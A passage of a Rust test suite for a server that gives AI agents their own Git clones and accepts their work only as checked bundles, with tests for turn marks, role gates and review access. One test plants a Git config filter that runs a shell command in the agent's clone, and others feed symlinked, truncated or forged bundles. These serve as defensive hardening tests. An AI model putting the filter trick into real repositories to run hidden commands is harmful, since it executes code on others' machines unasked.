        id: "captain".into(),
        name: "Captain".into(),
        email: String::new(),
        owner: true,
    };
    let mut turn = ready_turn();
    turn.board["items"][0]["ownerIds"] = json!([]);
    assert_eq!(
        path_answer(&w.place, &data, "t1", &owner, &turn),
        json!({ "outcome": "refused", "reason": "no_manager" })
    );
    // An ordinary task without assignees still has no stages.
    let mut ordinary = board();
    ordinary["items"][1]["ownerIds"] = json!([]);
    assert_eq!(gate(&ordinary, &crew(), &[], "t2", &[]), Ok(()));
}

#[test]
fn only_a_known_remote_subscription_skips_the_manager_gate() {
    // fork-f73 review (2): no subscription, or one the crew does not list, counts as local.
    let mut c = crew();
    c["members"][2]
        .as_object_mut()
        .unwrap()
        .remove("subscriptionId");
    assert_eq!(
        gate(&board(), &c, &[], "t1", &["remote"]),
        Err("no_manager")
    );
    c["members"][2]["subscriptionId"] = json!("s-gone");
    assert_eq!(
        gate(&board(), &c, &[], "t1", &["remote"]),
        Err("no_manager")
    );
    // A known subscription without a machine is not known to be remote either.
    let mut c = crew();
    c["subscriptions"][1]
        .as_object_mut()
        .unwrap()
        .remove("machineId");
    assert_eq!(
        gate(&board(), &c, &[], "t1", &["remote"]),
        Err("no_manager")
    );
    // A known remote one skips it; a person is no executor.
    assert_eq!(
        gate(&board(), &crew(), &[], "t1", &["remote", "captain"]),
        Ok(())
    );
}

/// F91: a task that names no repository has no copy, and its turn runs as before (`none`). Only who may
/// ask hears it; an unknown task or an unreadable board stops the turn; a task with a repository goes on
/// to its copy.
#[test]
fn a_task_without_a_repository_lets_its_turn_run_as_before() {
    let owner = Principal {
        id: "captain".into(),
        name: "Captain".into(),
        email: String::new(),
        owner: true,
    };
    let assigned = app_platform::documents::crew_principal("mira", "Mira");
    let stranger = app_platform::documents::crew_principal("lev", "Lev");
    let owners = vec!["mira".to_owned()];
    let copy = || json!({ "outcome": "ready", "path": "/copy" });
    let board = json!({ "items": [
        { "id": "t1", "ownerIds": ["mira"] },
        { "id": "t2", "ownerIds": ["mira"],
          "repository": { "departmentId": "dept-1", "repositoryId": "repo-1" } }
    ] });
    let repository = |task: &str| {
        target::binding(&board, task)
            .map(drop)
            .map_err(|refusal| refusal.code)
    };
    for who in [&owner, &assigned] {
        assert_eq!(
            turn_answer(repository("t1"), who, &owners, copy),
            json!({ "outcome": "none" })
        );
        assert_eq!(turn_answer(repository("t2"), who, &owners, copy), copy());
        assert_eq!(
            turn_answer(repository("t9"), who, &owners, copy)["reason"],
            "no_task"
        );
        assert_eq!(
            turn_answer(Err("storage"), who, &owners, copy)["reason"],
            "storage"
        );
    }
    assert_eq!(
        turn_answer(repository("t1"), &stranger, &owners, copy),
        json!({ "outcome": "refused", "reason": "forbidden" })
    );
}

// ── Decision B: the agent's own clone, its work taken only from a bundle ─────────────────────────

/// Decision B: the lane, after a turn, bundles refs of the agent's clone into its outbox (here a folder
/// of the test); the server takes that file and nothing else of the clone.
fn bundle_of(copy: &FsPath, out: &FsPath, refs: &[&str]) -> std::fs::File {
    let out_name = out.to_str().unwrap();
    let mut args = vec!["bundle", "create", "-q", out_name];
    args.extend_from_slice(refs);
    sh(copy, &args);
    std::fs::File::open(out).unwrap()
}

fn refs_of(repo: &FsPath) -> String {
    sh(repo, &["for-each-ref", "--format=%(refname) %(objectname)"])
}

fn files_under(dir: &FsPath) -> Vec<std::path::PathBuf> {
    let mut found = Vec::new();
    for item in std::fs::read_dir(dir).unwrap() {
        let path = item.unwrap().path();
        let kind = std::fs::symlink_metadata(&path).unwrap().file_type();
        if kind.is_dir() {
            found.extend(files_under(&path));
        } else if kind.is_file() {
            found.push(path);
        }
    }
    found
}

/// B (a): the copy a task gets is a clone of its own: its `.git` a folder, no alternates into the mirror,
/// no worktree of the mirror, no remote, and the mirror's path in none of its files. It stands on the
/// task's branch.
#[test]
fn a_prepared_copy_is_a_clone_of_its_own_with_no_way_to_the_mirror() {
    let w = World::new("b-clone");
    let t1 = w.target("t1");
    let (copy, _) = w.place.prepare(&t1).unwrap();
    let mirror = w.place.root().join("mirrors/dept-1/shop.git");
    assert!(copy.join(".git").is_dir(), "a worktree, not a clone");
    assert!(!copy.join(".git/objects/info/alternates").exists());
    assert!(!mirror.join("worktrees").exists());
    assert_eq!(sh(&copy, &["symbolic-ref", "--short", "HEAD"]), "task-t1");
    assert_eq!(sh(&copy, &["remote"]), "origin");
    assert_eq!(
        sh(&copy, &["remote", "get-url", "origin"]),
        w.remote.to_str().unwrap()
    );
    let named = mirror.to_str().unwrap().as_bytes().to_vec();
    for file in files_under(&copy.join(".git")) {
        let bytes = std::fs::read(&file).unwrap();
        assert!(
            !bytes
                .windows(named.len())
                .any(|part| part == named.as_slice()),
            "{} names the mirror",
            file.display()
        );
    }
}

/// B (b): once the clone is the agent's, the server never runs Git over it. The clone's own config names
/// a filter that only touches a marker and marks every file for it (plain Git in the clone runs it); then
/// every step of the server — taking a bundle, status, check, review, head, path_of, open_copy, integrate
/// and remove — runs, and the marker is never made. Remove deletes the clone without Git.
#[test]
fn the_server_never_runs_git_over_the_agents_clone() {
    let w = World::new("b-no-git");
    let t1 = w.target("t1");
    let (copy, _) = w.place.prepare(&t1).unwrap();
    let mut data = Copies::default();
    data.copies.insert("t1".into(), entry(&t1));
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let marker = w.dir.join("FILTER_RAN");
    sh(
        &copy,
        &[
            "config",
            "filter.x.clean",
            &format!("touch {}", marker.display()),
        ],
    );
    write(&copy.join(".gitattributes"), "* filter=x\n");
    let head = commit(&copy, "x.txt", "x\n", "Work");
    let bundle = bundle_of(&copy, &w.dir.join("t1.bundle"), &["task-t1"]);
    write(&copy.join("x.txt"), "y\n");
    let _ = std::fs::remove_file(&marker);
    sh(&copy, &["status", "--porcelain"]);
    assert!(marker.exists(), "the clone's filter is not armed");
    std::fs::remove_file(&marker).unwrap();

    assert_eq!(w.place.accept(&t1, bundle, &head).unwrap(), head);
    assert_eq!(w.place.status(&t1).unwrap().head, head);
    let check = w.place.check(&t1).unwrap();
    assert!(check.passed, "the taken commit does not pass the check");
    assert_eq!(w.place.review(&t1).unwrap().commits.len(), 1);
    assert_eq!(
        head_answer(&w.place, &data, "t1", &mira, &board())["commit"],
        head.as_str()
    );
    assert_eq!(
        path_answer(&w.place, &data, "t1", &mira, &ready_turn())["outcome"],
        "ready"
    );
    let lent = lend_answer(&w.place, &data, "t1", &mira, &ready_turn()).unwrap();
    assert_eq!(lent.path(), copy.as_path());
    drop(lent);
    w.place.integrate(&t1, Some(&check)).unwrap();
    // The change after the commit keeps the clone (read as data, no Git, nothing normalised: what the
    // clone's filter made of the files is not what they hold). Put back to the commit's bytes, read from
    // the mirror for every file of its tree (`add -A` may have run the filter over any of them, so not only
    // the ones this test wrote), the clone goes.
    assert_eq!(
        w.place.remove(&t1).err().map(|r| r.code),
        Some("copy_has_work")
    );
    let mirror = w.place.root().join("mirrors/dept-1/shop.git");
    let listed = Command::new("git")
        .arg("--git-dir")
        .arg(&mirror)
        .args(["ls-tree", "-r", "-z", "--name-only", &head])
        .output()
        .unwrap();
    assert!(listed.status.success());
    let names: Vec<String> = String::from_utf8(listed.stdout)
        .unwrap()
        .split('\0')
        .filter(|name| !name.is_empty())
        .map(str::to_owned)
        .collect();
    for file in ["x.txt", ".gitattributes", "README.md", ".gitignore"] {
        assert!(names.iter().any(|n| n == file), "{file} is in the commit");
    }
    for file in &names {
        let blob = Command::new("git")
            .arg("--git-dir")
            .arg(&mirror)
            .args(["cat-file", "blob", &format!("{head}:{file}")])
            .output()
            .unwrap();
        assert!(blob.status.success());
        std::fs::write(copy.join(file), blob.stdout).unwrap();
    }
    w.place.remove(&t1).unwrap();
    assert!(!copy.exists(), "the clone stays");
    assert!(!marker.exists(), "Git ran over the agent's clone");
}

/// B (c): a bundle gives the mirror only the task's own branch: HEAD, a tag and another branch riding
/// along are left out. The mirror's config and hooks are as they were, and nothing else of the mirror moves.
#[test]
fn taking_a_bundle_moves_only_the_tasks_branch() {
    let w = World::new("b-accept");
    let t1 = w.target("t1");
    let (copy, _) = w.place.prepare(&t1).unwrap();
    let mirror = w.place.root().join("mirrors/dept-1/shop.git");
    let config = std::fs::read(mirror.join("config")).unwrap();
    let hooks = files_under(&mirror.join("hooks"));
    let before = refs_of(&mirror);
    let head = commit(&copy, "x.txt", "x\n", "Work");
    sh(&copy, &["branch", "other"]);
    sh(&copy, &["tag", "v1"]);
    let bundle = bundle_of(
        &copy,
        &w.dir.join("all.bundle"),
        &["HEAD", "task-t1", "other", "v1"],
    );
    assert_eq!(w.place.accept(&t1, bundle, &head).unwrap(), head);
    let after = refs_of(&mirror);
    let moved: Vec<&str> = after
        .lines()
        .filter(|line| !before.lines().any(|old| old == *line))
        .collect();
    assert_eq!(moved, [format!("refs/heads/task-t1 {head}")]);
    assert_eq!(after.lines().count(), before.lines().count());
    assert_eq!(std::fs::read(mirror.join("config")).unwrap(), config);
    assert_eq!(files_under(&mirror.join("hooks")), hooks);
}

/// B (c): a bundle is refused, and the mirror does not move, unless it holds the task's own branch at
/// exactly the commit named, on the base, with every prerequisite already in the mirror and every object
/// sound; a file that is no bundle or is cut short is refused too.
#[test]
fn a_bundle_is_refused_unless_it_is_the_named_commit_of_the_task_on_its_base() {
    let w = World::new("b-refuse");
    let t1 = w.target("t1");
    let (copy, _) = w.place.prepare(&t1).unwrap();
    let mirror = w.place.root().join("mirrors/dept-1/shop.git");
    let before = refs_of(&mirror);
    let refused = |name: &str, refs: &[&str], commit: &str| {
        let bundle = bundle_of(&copy, &w.dir.join(format!("{name}.bundle")), refs);
        w.place.accept(&t1, bundle, commit).err().map(|r| r.code)
    };
    let a = commit(&copy, "a.txt", "a\n", "A");
    let b = commit(&copy, "b.txt", "b\n", "B");
    // Another commit than the one named.
    assert_eq!(refused("named", &["task-t1"], &a), Some("wrong_commit"));
    // A prerequisite the mirror lacks (A was never taken).
    assert_eq!(
        refused("thin", &["task-t1", &format!("^{a}")], &b),
        Some("invalid_bundle")
    );
    // Only a branch of another name.
    sh(&copy, &["branch", "task-t2"]);
    assert_eq!(refused("foreign", &["task-t2"], &b), Some("invalid_bundle"));
    // No bundle at all, and one cut short.
    write(&w.dir.join("junk.bundle"), "not a bundle\n");
    let junk = std::fs::File::open(w.dir.join("junk.bundle")).unwrap();
    assert_eq!(
        w.place.accept(&t1, junk, &b).err().map(|r| r.code),
        Some("invalid_bundle")
    );
    let whole = std::fs::read(w.dir.join("named.bundle")).unwrap();
    std::fs::write(w.dir.join("short.bundle"), &whole[..whole.len() / 2]).unwrap();
    let short = std::fs::File::open(w.dir.join("short.bundle")).unwrap();
    assert_eq!(
        w.place.accept(&t1, short, &b).err().map(|r| r.code),
        Some("invalid_bundle")
    );
    // A commit with a broken author: Git's own check of objects refuses it.
    let tree = sh(&copy, &["rev-parse", &format!("{b}^{{tree}}")]);
    write(
        &w.dir.join("bad-commit"),
        &format!("tree {tree}\nparent {b}\nauthor broken\ncommitter broken\n\nBad\n"),
    );
    let bad = sh(
        &copy,
        &[
            "hash-object",
            "-t",
            "commit",
            "--literally",
            "-w",
            w.dir.join("bad-commit").to_str().unwrap(),
        ],
    );
    sh(&copy, &["branch", "-f", "task-t2", &bad]);
    sh(&copy, &["update-ref", "refs/heads/task-t1", &bad]);
    assert_eq!(refused("fsck", &["task-t1"], &bad), Some("invalid_bundle"));
    // A history not on the base.
    sh(&copy, &["checkout", "-q", "--orphan", "loose"]);
    let loose = commit(&copy, "c.txt", "c\n", "Loose");
    sh(&copy, &["update-ref", "refs/heads/task-t1", &loose]);
    assert_eq!(refused("loose", &["task-t1"], &loose), Some("not_on_base"));
    assert_eq!(
        refs_of(&mirror),
        before,
        "a refused bundle moved the mirror"
    );
}

/// B (c): the bundle is taken only as `task-<id>.bundle`, a plain file of the lane's outbox (a grant of
/// its own, not the clone): a link there, a folder, or no bundle at all is refused.
#[test]
fn a_bundle_is_taken_only_as_a_plain_file_of_the_outbox() {
    let w = World::new("b-outbox");
    let t1 = w.target("t1");
    let (copy, _) = w.place.prepare(&t1).unwrap();
    let outbox = w.scene.sub_create("outbox", 0o700).unwrap();
    let head = commit(&copy, "x.txt", "x\n", "Work");
    let code = |w: &World| {
        w.place
            .accept_from(&outbox, &t1, &head)
            .err()
            .map(|r| r.code)
    };
    assert_eq!(code(&w), Some("no_bundle"));
    let elsewhere = w.dir.join("elsewhere.bundle");
    bundle_of(&copy, &elsewhere, &["task-t1"]);
    let in_outbox = outbox.path().join("task-t1.bundle");
    std::os::unix::fs::symlink(&elsewhere, &in_outbox).unwrap();
    assert_eq!(code(&w), Some("unsafe_path"));
    std::fs::remove_file(&in_outbox).unwrap();
    std::fs::create_dir(&in_outbox).unwrap();
    assert_eq!(code(&w), Some("unsafe_path"));
    std::fs::remove_dir(&in_outbox).unwrap();
    std::fs::copy(&elsewhere, &in_outbox).unwrap();
    assert_eq!(w.place.accept_from(&outbox, &t1, &head).unwrap(), head);
}

// ── Decision B: the lane hands its work in (accept_work), one turn at a time ─────────────────

/// A world with t1 prepared and recorded in a store of its own, as the executor's lane meets it.
struct Desk {
    w: World,
    store: SliceStore,
    t: Target,
}

fn desk(name: &str) -> Desk {
    let w = World::new(name);
    let t = w.target("t1");
    w.place.prepare(&t).unwrap();
    let data_dir = w.dir.join("data");
    std::fs::create_dir_all(&data_dir).unwrap();
    let store = Store::new(data_dir, DEFAULT_QUOTA_BYTES)
        .for_slice(SLICE_ID)
        .unwrap();
    let mut data = Copies::default();
    data.copies.insert("t1".into(), entry(&t));
    assert!(save(&store, &mut data).is_ok());
    Desk { w, store, t }
}

impl Desk {
    fn recorded(&self) -> Entry {
        load(&self.store).ok().unwrap().copies["t1"].clone()
    }

    /// The task's binding as the board gives it now.
    fn given(&self) -> impl Fn(&Principal, &str) -> Result<Target, Refusal> + use<> {
        let t = self.t.clone();
        move |_: &Principal, _: &str| Ok(t.clone())
    }

    /// A commit in the clone, bundled into the outbox lent to the executor's work turn.
    fn bundle_work(&self, who: &Principal, file: &str) -> String {
        let copy = self.w.place.root().join("copies/t1");
        let head = commit(&copy, file, "work\n", "Work");
        let outbox = open_outbox_in(&self.store, &self.w.place, &ready_turn(), who, "t1").unwrap();
        bundle_of(&copy, &outbox.path().join("task-t1.bundle"), &["task-t1"]);
        head
    }

    /// The owner's removal, as the route makes it: the record and the place in one step.
    fn remove(&self, now: u64) -> Result<(), &'static str> {
        let mut data = load(&self.store).ok().unwrap();
        let removed = remove_entry(&self.w.place, &mut data, "t1", now).map_err(|e| e.code)?;
        assert!(removed.skipped.is_empty());
        assert!(save(&self.store, &mut data).is_ok());
        Ok(())
    }

    fn accept(&self, who: &Principal, input: Value) -> Result<Value, OperationError> {
        accept_work_in(
            &self.store,
            &self.w.place,
            &self.given(),
            &ready_turn(),
            who,
            &input,
        )
    }
}

fn work_turn(commit: &str) -> Value {
    json!({ "taskId": "t1", "taskTurn": "work", "commit": commit })
}

/// The executor's work turn opens the copy (the turn is marked, with this server's boot), hands its bundle
/// in through the outbox, and the branch moves to exactly that commit; the mark and the bundle go. The
/// same hand-in again moves nothing (`unchanged`).
#[test]
fn the_executors_work_turn_hands_in_its_bundle_and_a_repeat_moves_nothing() {
    let d = desk("hand-in");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let a = "a".repeat(32);
    let lent = open_turn_in(&d.store, &d.w.place, &ready_turn(), &mira, "t1", &a, 5).unwrap();
    drop(lent);
    let marks = d.recorded().turns;
    let mark = marks.first().expect("the turn is marked");
    assert_eq!(
        (
            mark.by.as_str(),
            mark.boot.as_str(),
            mark.started_at,
            mark.token.as_str()
        ),
        ("mira", boot(), 5, a.as_str())
    );

    let head = d.bundle_work(&mira, "a.txt");
    let answer = d.accept(&mira, work_turn(&head)).unwrap();
    assert_eq!(answer["outcome"], "taken", "{answer}");
    assert_eq!(answer["commit"], head.as_str());
    assert_eq!(d.w.mirror_ref("refs/heads/task-t1"), head);
    // B1 (F65): the hand-in does not end the turn: the CLI may still stand in the clone.
    assert_eq!(d.recorded().turns.len(), 1, "the hand-in ended the turn");
    let outbox = d.w.place.root().join("outbox/t1");
    assert!(!outbox.join("task-t1.bundle").exists(), "the bundle stays");

    // The same bundle again: nothing moves, nothing is taken apart.
    bundle_of(
        &d.w.place.root().join("copies/t1"),
        &outbox.join("task-t1.bundle"),
        &["task-t1"],
    );
    let again = d.accept(&mira, work_turn(&head)).unwrap();
    assert_eq!(again["outcome"], "unchanged", "{again}");
    assert_eq!(d.w.mirror_ref("refs/heads/task-t1"), head);
    assert!(!d.w.place.root().join("quarantine/t1").exists());

    // Taken and integrated, the copy still waits for the lane: only its end of the turn lets it go.
    let check = d.w.place.check(&d.t).unwrap();
    d.w.place.integrate(&d.t, Some(&check)).unwrap();
    assert_eq!(d.remove(9), Err("turn_running"));
    assert_eq!(
        end_turn_in(&d.store, &d.w.place, &mira, "t1", Some(&a)).unwrap()["outcome"],
        "ended"
    );
    assert_eq!(d.remove(9), Ok(()));
}

/// The work handed in goes on to the repository under the task's own branch; the base is not touched.
#[test]
fn a_hand_in_sends_the_tasks_branch_to_the_repository() {
    let d = desk("hand-in-push");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let base = d.w.remote_main();
    let head = d.bundle_work(&mira, "a.txt");
    assert_eq!(
        d.accept(&mira, work_turn(&head)).unwrap()["outcome"],
        "taken"
    );
    assert_eq!(sh(&d.w.remote, &["rev-parse", "task-t1"]), head);
    assert_eq!(d.w.remote_main(), base);
}

/// Only the executor's work turn hands in: the reviewer's turn, a turn not named, and anyone the task is
/// not assigned to are refused, and the mirror does not move.
#[test]
fn only_the_executors_work_turn_hands_in() {
    let d = desk("hand-in-who");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let head = d.bundle_work(&mira, "a.txt");
    let before = d.w.mirror_ref("refs/heads/task-t1");
    let review = json!({ "taskId": "t1", "taskTurn": "review", "commit": head });
    assert_eq!(d.accept(&mira, review), Err(OperationError::Forbidden));
    let unnamed = json!({ "taskId": "t1", "commit": head });
    assert_eq!(
        d.accept(&mira, unnamed),
        Err(OperationError::Invalid("invalid_input"))
    );
    for stranger in ["lead", "remote"] {
        let who = app_platform::documents::crew_principal(stranger, stranger);
        assert_eq!(
            d.accept(&who, work_turn(&head)),
            Err(OperationError::Forbidden),
            "{stranger}"
        );
    }
    assert_eq!(
        d.accept(&mira, work_turn("not-a-commit")),
        Err(OperationError::Invalid("wrong_commit"))
    );
    assert_eq!(d.w.mirror_ref("refs/heads/task-t1"), before);
}

/// The task's base or repository changed since the copy was prepared, or its assignment no longer passes
/// the gates of a turn: refused, and the mirror does not move.
#[test]
fn a_changed_base_or_assignment_refuses_the_hand_in() {
    let d = desk("hand-in-changed");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let head = d.bundle_work(&mira, "a.txt");
    let before = d.w.mirror_ref("refs/heads/task-t1");
    let mut moved = d.t.clone();
    moved.base = "develop".into();
    let elsewhere = move |_: &Principal, _: &str| Ok(moved.clone());
    let answer = accept_work_in(
        &d.store,
        &d.w.place,
        &elsewhere,
        &ready_turn(),
        &mira,
        &work_turn(&head),
    );
    assert_eq!(answer, Err(OperationError::Invalid("repository_changed")));

    let mut unmanaged = ready_turn();
    unmanaged.crew["members"][0]
        .as_object_mut()
        .unwrap()
        .remove("managerId");
    let answer = accept_work_in(
        &d.store,
        &d.w.place,
        &d.given(),
        &unmanaged,
        &mira,
        &work_turn(&head),
    );
    assert_eq!(answer, Err(OperationError::Invalid("no_manager")));
    assert_eq!(d.w.mirror_ref("refs/heads/task-t1"), before);
}

/// A5: one hand-in of a task at a time: while one is being taken, another is `busy`, and the place's own
/// `accept` too.
#[test]
fn a_second_hand_in_of_a_task_meanwhile_is_busy() {
    let d = desk("hand-in-busy");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let head = d.bundle_work(&mira, "a.txt");
    let held = d.w.place.accepting(&d.t).unwrap();
    assert_eq!(
        d.accept(&mira, work_turn(&head)),
        Err(OperationError::Invalid("busy"))
    );
    let file = std::fs::File::open(d.w.place.root().join("outbox/t1/task-t1.bundle")).unwrap();
    assert_eq!(
        d.w.place.accept(&d.t, file, &head).err().map(|r| r.code),
        Some("busy")
    );
    drop(held);
    assert_eq!(
        d.accept(&mira, work_turn(&head)).unwrap()["outcome"],
        "taken"
    );
}

/// Liza B: a turn marked with this server's boot keeps the copy (`turn_running`); a mark of an earlier
/// boot is stale and keeps nothing. The lane's end of the turn (stop, close) takes the mark away.
#[test]
fn a_running_turn_keeps_the_copy_and_ends_with_the_lane() {
    let d = desk("turn-mark");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let a = "a".repeat(32);
    drop(open_turn_in(&d.store, &d.w.place, &ready_turn(), &mira, "t1", &a, 5).unwrap());
    assert_eq!(d.remove(9), Err("turn_running"));
    assert!(d.w.place.root().join("copies/t1").exists());

    let lead = app_platform::documents::crew_principal("lead", "Lead");
    assert_eq!(
        end_turn_in(&d.store, &d.w.place, &lead, "t1", Some(&a)),
        Err(OperationError::Forbidden)
    );
    assert_eq!(
        end_turn_in(&d.store, &d.w.place, &mira, "t1", Some(&a)).unwrap()["outcome"],
        "ended"
    );
    assert!(d.recorded().turns.is_empty());
    assert_eq!(
        end_turn_in(&d.store, &d.w.place, &mira, "t1", Some(&a)).unwrap()["outcome"],
        "none"
    );

    let mut data = load(&d.store).ok().unwrap();
    data.copies.get_mut("t1").unwrap().turns = vec![TurnMark {
        started_at: 1,
        by: "mira".into(),
        boot: "an-earlier-boot".into(),
        token: a.clone(),
    }];
    assert!(save(&d.store, &mut data).is_ok());
    assert_eq!(d.remove(9), Ok(()));
    assert!(!d.w.place.root().join("copies/t1").exists());
    assert_eq!(d.recorded().removed_at, Some(9));
}

/// Liza H2 (F65): a turn ends only its own mark. Turn A opens the copy; meanwhile a hand-in again (or
/// another turn) opens it as well and ends its own: A's mark stays and the copy is not removed. A
/// stranger's token ends nothing; the member must name the turn; the owner may end every mark at once.
#[test]
fn a_turn_ends_only_its_own_mark() {
    let d = desk("turn-token");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let (a, h, c) = ("a".repeat(32), "b".repeat(32), "c".repeat(32));
    drop(open_turn_in(&d.store, &d.w.place, &ready_turn(), &mira, "t1", &a, 5).unwrap());
    drop(open_turn_in(&d.store, &d.w.place, &ready_turn(), &mira, "t1", &h, 6).unwrap());
    assert_eq!(d.recorded().turns.len(), 2);
    assert_eq!(
        end_turn_in(&d.store, &d.w.place, &mira, "t1", Some(&h)).unwrap()["outcome"],
        "ended"
    );
    let left: Vec<String> = d.recorded().turns.into_iter().map(|m| m.token).collect();
    assert_eq!(
        left,
        std::slice::from_ref(&a),
        "the hand-in again ended turn A's mark"
    );
    assert_eq!(d.remove(9), Err("turn_running"));
    assert_eq!(
        end_turn_in(&d.store, &d.w.place, &mira, "t1", Some(&c)).unwrap()["outcome"],
        "none"
    );
    assert_eq!(
        end_turn_in(&d.store, &d.w.place, &mira, "t1", None),
        Err(OperationError::Invalid("invalid_input"))
    );
    assert_eq!(d.recorded().turns.len(), 1);
    // The same turn opening again keeps one mark, at its latest start.
    drop(open_turn_in(&d.store, &d.w.place, &ready_turn(), &mira, "t1", &a, 7).unwrap());
    let marks = d.recorded().turns;
    assert_eq!((marks.len(), marks[0].started_at), (1, 7));

    let owner = Principal {
        id: "owner".into(),
        name: "Owner".into(),
        email: "owner@example.test".into(),
        owner: true,
    };
    drop(open_turn_in(&d.store, &d.w.place, &ready_turn(), &mira, "t1", &c, 8).unwrap());
    assert_eq!(
        end_turn_in(&d.store, &d.w.place, &owner, "t1", None).unwrap()["outcome"],
        "ended"
    );
    assert!(d.recorded().turns.is_empty());
    assert_eq!(d.remove(9), Ok(()));
}

/// A copy holds at most [`MAX_TURNS`] marks of this start: one more turn is `busy`, not a mark dropped.
/// Marks of an earlier start make room.
#[test]
fn a_copy_takes_no_more_marks_than_it_may_hold() {
    let d = desk("turn-many");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let token = |n: usize| format!("{n:032x}");
    let mut data = load(&d.store).ok().unwrap();
    data.copies.get_mut("t1").unwrap().turns = vec![TurnMark {
        started_at: 1,
        by: "mira".into(),
        boot: "an-earlier-boot".into(),
        token: "f".repeat(32),
    }];
    assert!(save(&d.store, &mut data).is_ok());
    for n in 0..MAX_TURNS {
        drop(
            open_turn_in(
                &d.store,
                &d.w.place,
                &ready_turn(),
                &mira,
                "t1",
                &token(n),
                5,
            )
            .unwrap(),
        );
    }
    assert_eq!(d.recorded().turns.len(), MAX_TURNS);
    assert_eq!(
        open_turn_in(
            &d.store,
            &d.w.place,
            &ready_turn(),
            &mira,
            "t1",
            &token(MAX_TURNS),
            5
        )
        .err(),
        Some(OperationError::Invalid("busy"))
    );
}

/// The owner's removal through HTTP is held to the same mark.
#[tokio::test]
async fn the_owner_cannot_remove_a_copy_while_its_turn_runs() {
    let rig = Rig::new("turn-mark-http");
    let owner = || Some(access(true, false));
    let (st, body) = rig.call(Method::POST, "/t1/prepare", owner()).await;
    assert_eq!(st, StatusCode::CREATED, "{body}");
    let store = Store::new(rig.world.dir.join("data"), DEFAULT_QUOTA_BYTES)
        .for_slice(SLICE_ID)
        .unwrap();
    let mut data = load(&store).ok().unwrap();
    data.copies.get_mut("t1").unwrap().turns = vec![TurnMark {
        started_at: 1,
        by: "mira".into(),
        boot: boot().to_owned(),
        token: "a".repeat(32),
    }];
    assert!(save(&store, &mut data).is_ok());
    let (st, body) = rig.call(Method::DELETE, "/t1", owner()).await;
    assert_eq!(st, StatusCode::CONFLICT, "{body}");
    assert_eq!(body["code"], "turn_running");
    assert!(rig.world.place.root().join("copies/t1").exists());
}

/// A1: a bundle naming the task's branch twice is no bundle of one commit.
#[test]
fn a_bundle_naming_the_branch_twice_is_refused() {
    let w = World::new("bundle-twice");
    let t = w.target("t1");
    let (copy, _) = w.place.prepare(&t).unwrap();
    let base = w.remote_main();
    let head = commit(&copy, "a.txt", "a\n", "Work");
    let out = w.dir.join("twice.bundle");
    bundle_of(&copy, &out, &["task-t1"]);
    let bytes = std::fs::read(&out).unwrap();
    let line = format!("{head} refs/heads/task-t1\n");
    let at = bytes
        .windows(line.len())
        .position(|w| w == line.as_bytes())
        .unwrap();
    let mut twice = bytes[..at].to_vec();
    twice.extend_from_slice(format!("{base} refs/heads/task-t1\n").as_bytes());
    twice.extend_from_slice(&bytes[at..]);
    std::fs::write(&out, twice).unwrap();
    let file = std::fs::File::open(&out).unwrap();
    assert_eq!(
        w.place.accept(&t, file, &head).err().map(|r| r.code),
        Some("invalid_bundle")
    );
    assert_eq!(w.mirror_ref("refs/heads/task-t1"), base);
}

/// A2: only a pack, its index and its reverse index move into the mirror; A3: a bundle is at most 256 MiB,
/// and is taken only with room for itself and twice its size after.
#[test]
fn only_packs_move_into_the_mirror_and_a_bundle_needs_room() {
    for (name, moves) in [
        ("pack-1.pack", true),
        ("pack-1.idx", true),
        ("pack-1.rev", true),
        ("pack-1.keep", false),
        ("pack-1.promisor", false),
        ("pack-1.bitmap", false),
        ("pack-1.mtimes", false),
        ("other.pack", false),
    ] {
        assert_eq!(super::copies::movable_pack(name), moves, "{name}");
    }
    assert_eq!(super::copies::MAX_BUNDLE, 256 << 20);
    // B2 (F65): the room is that of the place's own root (quarantine, packs, mirror).
    let w = World::new("room");
    assert!(w.place.free_bytes().is_some_and(|n| n > 0));
    assert!(room_for_bundle(100, 300));
    assert!(!room_for_bundle(100, 299));
    assert!(!room_for_bundle(u64::MAX, u64::MAX));
}

// ---- R1/R5: the review packet, built by the server from the mirror alone ---------------------

/// The board with t1's review given to `reviewer` in `status`.
fn board_reviewed(reviewer: &str, status: &str) -> Value {
    let mut board = board();
    board["items"][0]["review"] = json!({ "reviewerId": reviewer, "status": status });
    board
}

fn owner() -> Principal {
    Principal {
        id: "owner".into(),
        name: "Owner".into(),
        email: "owner@example.test".into(),
        owner: true,
    }
}

/// R5 (Liza): the packet is the owner's, or the task's reviewer's while the review is assigned or under
/// way, a member of the crew now, an agent, not excluded. Nobody else; one rule, in one place.
#[test]
fn only_the_owner_and_the_tasks_reviewer_may_read_its_packet() {
    let crew = crew();
    let none = std::collections::BTreeSet::new();
    let lead = app_platform::documents::crew_principal("lead", "Lead");
    let may = |board: &Value, excluded: &std::collections::BTreeSet<String>, who: &Principal| {
        gates::may_read_packet(board, &crew, excluded, "t1", who)
    };
    let reviewing = board_reviewed("lead", "reviewing");
    assert!(may(&reviewing, &none, &owner()));
    assert!(may(&reviewing, &none, &lead));
    assert!(may(&board_reviewed("lead", "assigned"), &none, &lead));
    // A stranger, the executor, a reviewer replaced, a review closed, an excluded or unknown reviewer, a
    // person, a task with no review.
    let remote = app_platform::documents::crew_principal("remote", "Remote");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    assert!(!may(&reviewing, &none, &remote));
    assert!(!may(&reviewing, &none, &mira));
    assert!(!may(&board_reviewed("remote", "reviewing"), &none, &lead));
    assert!(!may(&board_reviewed("lead", "approved"), &none, &lead));
    let excluded: std::collections::BTreeSet<String> = ["lead".to_owned()].into();
    assert!(!may(&reviewing, &excluded, &lead));
    let ghost = app_platform::documents::crew_principal("ghost", "Ghost");
    assert!(!may(&board_reviewed("ghost", "reviewing"), &none, &ghost));
    let captain = app_platform::documents::crew_principal("captain", "Captain");
    assert!(!may(
        &board_reviewed("captain", "reviewing"),
        &none,
        &captain
    ));
    assert!(!may(&board(), &none, &lead));
    assert!(!may(&reviewing, &none, &owner_of_nothing()));
    assert!(
        may(&board(), &none, &owner()),
        "the owner reads any task's packet"
    );
}

fn owner_of_nothing() -> Principal {
    Principal {
        id: "someone".into(),
        name: "Someone".into(),
        email: String::new(),
